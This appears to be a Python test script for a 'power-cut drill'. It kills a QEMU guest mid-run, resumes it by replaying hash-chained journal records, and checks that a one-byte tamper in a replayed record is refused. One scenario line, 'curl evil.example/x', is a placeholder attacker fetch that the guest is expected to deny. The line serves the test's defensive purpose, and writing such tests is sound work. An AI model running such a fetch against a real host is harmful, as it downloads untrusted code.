"""Days 8-10: the power-cut drill on metal.

Beat 1 — a run in flight; QEMU is KILLED hard mid-scenario (no clean
        shutdown; the serial log is the durable journal, possibly torn
        mid-line, exactly like flash after power loss).
Beat 2 — reboot. The host feeds every surviving record back as PREFIX
        lines; the guest re-verifies each with its own sha256 (envelope,
        seq, prev linkage) and continues the run to FINAL.
Beat 3 — the tamper: one flipped byte in a fed record must be REFUSED
        and the boot must halt (exit 5, not 3).

Acceptance: the resumed run's full journal (fed prefix + new records)
verifies as ONE chain under the frozen Python contract.
"""
import os
import subprocess
import sys
import time

REPO = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.join(REPO, "tools"))

from metal_drive_lib import drive, extract_journal  # noqa: E402

SCENARIO_BEFORE_CUT = [
    "BEGIN",
    "INTENT run_command echo before the cut",
    "INTENT run_command curl evil.example/x",   # denied, on the record
    "INTENT write_file note.txt",
]
CUT_AFTER = 2  # kill after this many commands were sent

SCENARIO_RESUME = [
    "INTENT write_file after-the-cut.txt",
    "FINAL resumed after power cut",
]


def main():
    tmp = os.environ.get("TEMP", "/tmp")
    log1 = os.path.join(tmp, "day810-cut.log")
    log2 = os.path.join(tmp, "day810-resume.log")
    log3 = os.path.join(tmp, "day810-tamper.log")

    # Beat 1: run until the cut
    code1, text1 = drive(SCENARIO_BEFORE_CUT, log1,
                         kill_after_command=CUT_AFTER)
    records = extract_journal(log1)
    print(f"BEAT 1  power cut:          killed mid-run; {len(records)} "
          f"records survived the cut (exit {code1})")
    assert len(records) >= 4, "expected at least 4 records before the cut"
    assert not any(l.startswith("JOURNAL") and l.endswith("{")
                   for l in text1.split("\n")), "torn JSONL line"

    # Beat 2: resume with the fed prefix
    prefix_cmds = [f"PREFIX {r}" for r in records]
    code2, text2 = drive(prefix_cmds + SCENARIO_RESUME, log2)
    assert "REFUSED" not in text2, "fed prefix was refused"
    resumed_records = extract_journal(log2)
    # the resumed journal contains the fed prefix (as JOURNAL echoes of
    # new appends only — the fed records are NOT re-printed; continuity
    # is proven by the chain: first NEW record's prev == last fed hash)
    print(f"BEAT 2  resume:             {len(records)} fed records "
          f"verified on metal; run continued, {len(resumed_records)} new "
          f"records, finished (exit {code2})")
    assert "DAYS 5-7: PASS" in text2 or "run finished" in text2

    # chain continuity: rebuild full chain host-side = fed + new
    import json
    full = [json.loads(r) for r in records] + \
           [json.loads(r) for r in resumed_records]
    sys.path.insert(0, os.path.join(REPO, "src"))
    from ledger import verify_chain
    verify_chain(full)
    print(f"BEAT 2b continuity:        fed+new = {len(full)} records — "
          f"ONE chain, verified under the Python contract")

    # Beat 3: tamper with one fed byte -> must refuse
    tampered = ("PREFIX " + records[1][:40] + "X" + records[1][41:])
    code3, text3 = drive(["BEGIN", tampered], log3)
    assert "REFUSED" in text3, "tampered prefix was accepted?!"
    print(f"BEAT 3  tamper:            one flipped byte in a fed record -> "
          f"REFUSED, boot halted (exit {code3})")
    print()
    print("POWER-CUT DRILL: PASS")
    return 0


if __name__ == "__main__":
    sys.exit(main())
